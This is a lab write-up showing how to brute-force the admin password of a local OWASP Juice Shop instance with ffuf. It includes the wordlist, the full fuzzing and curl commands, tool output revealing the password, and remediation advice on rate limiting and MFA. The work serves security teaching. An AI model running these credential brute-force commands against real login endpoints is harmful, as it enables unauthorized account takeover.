# A07 — Authentication Failures

> The login endpoint never locks or throttles, and admin's password is weak — so ffuf guesses it in a handful of tries.

| | |
|---|---|
| **OWASP Top 10:2025** | A07 — Authentication Failures |
| **Juice Shop challenge(s)** | Password Strength (⭐⭐) |
| **Vulnerability class** | Missing rate limiting / weak credential + credential brute force |
| **Tool used** | `ffuf` |
| **Target** | OWASP Juice Shop v20.5.0 @ `http://localhost:3000` |
| **Attacker box** | WSL Ubuntu 26.04 — `~/cli-tools/ffuf`, see [SETUP.md](SETUP.md) |

## 1. Background
Authentication Failures include weak passwords, missing lockout, and no brute-force protection. When the server answers login attempts with a clear success/failure signal and never throttles, an attacker can simply try passwords until one works — especially against a weak, well-known credential.

## 2. Prerequisites
- Lab running ([SETUP.md](SETUP.md)); `ffuf` in `~/cli-tools`.
- Target account: `admin@juice-sh.op`.

## 3. Reconnaissance — how you find it
1. Capture a login in DevTools/Burp: it's `POST /rest/user/login` with JSON `{"email":"…","password":"…"}`.
2. Note the response oracle: a **correct** password → `HTTP 200` + token (Size ~784); a **wrong** one → `HTTP 401`. That reliable difference is all a brute-forcer needs.
3. Repeated wrong attempts are **not** blocked — no CAPTCHA, no lockout, no delay — so the endpoint is brute-forceable.

## 4. Exploitation — step by step

### Step 1 — Build a candidate wordlist
A short common-password list proves the point (use `rockyou.txt` for a real run):
```bash
cd ~/cli-tools
printf '%s\n' password 123456 qwerty letmein welcome monkey \
  dragon football admin admin123 passw0rd iloveyou > /tmp/pw.txt
```

### Step 2 — Fuzz the password field
`FUZZ` marks the injection point; `-mc 200` keeps only successful logins:
```bash
./ffuf -u http://localhost:3000/rest/user/login -X POST \
  -H 'Content-Type: application/json' \
  -d '{"email":"admin@juice-sh.op","password":"FUZZ"}' \
  -w /tmp/pw.txt -mc 200 -t 10
```
Output:
```
        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/   v2.1.0

 :: Method           : POST
 :: URL              : http://localhost:3000/rest/user/login
 :: Wordlist         : FUZZ: /tmp/pw.txt
 :: Data             : {"email":"admin@juice-sh.op","password":"FUZZ"}
 :: Matcher          : Response status: 200
________________________________________________

admin123                [Status: 200, Size: 784, Words: 1, Lines: 1, Duration: 85ms]
:: Progress: [12/12] :: Job [1/1] :: 0 req/sec :: Duration: [0:00:00] :: Errors: 0 ::
```
ffuf tried all 12 candidates and flagged exactly one **200** hit: **`admin123`**. Everything else was a filtered 401.

### Step 3 — Observe the missing control
`Progress: [12/12]`, `Errors: 0`, no delay — the server never throttled or locked the account across a full run. The weak, guessable password + absent rate limit solves **Password Strength**.

### Step 4 — Use the credential
```bash
curl -s -X POST http://localhost:3000/rest/user/login \
  -H 'Content-Type: application/json' -d '{"email":"admin@juice-sh.op","password":"admin123"}' \
  | python3 -c 'import sys,json;print("login ok:",bool(json.load(sys.stdin)["authentication"]["token"]))'
# -> login ok: True
```

## 5. Proof it worked
```bash
curl -s http://localhost:3000/api/Challenges/ \
  | python3 -c 'import sys,json;print([c["name"] for c in json.load(sys.stdin)["data"] if c["solved"] and c["name"]=="Password Strength"])'
```

## Screenshot
![A07 — ffuf login brute force finds admin123](../screenshots/a07-cli.png)

## 6. Root cause
The login endpoint applies no rate limiting / account lockout and gives a clean 200-vs-401 oracle, while a privileged account is protected only by a weak, common password.

## 7. Impact
Unauthenticated attackers can brute-force credentials at full speed; a weak admin password yields full administrative takeover. The same gap enables large-scale credential stuffing.

## 8. Remediation
- Enforce **rate limiting + progressive lockout/backoff** on authentication; add CAPTCHA after N failures.
- Require strong passwords and screen against breached-password lists; add **MFA**.
- Alert on bursts of failed logins; use generic failure messages and constant-time comparisons.

## References
- OWASP Top 10: A07 Identification and Authentication Failures
- OWASP Authentication Cheat Sheet; CWE-307: Improper Restriction of Excessive Authentication Attempts
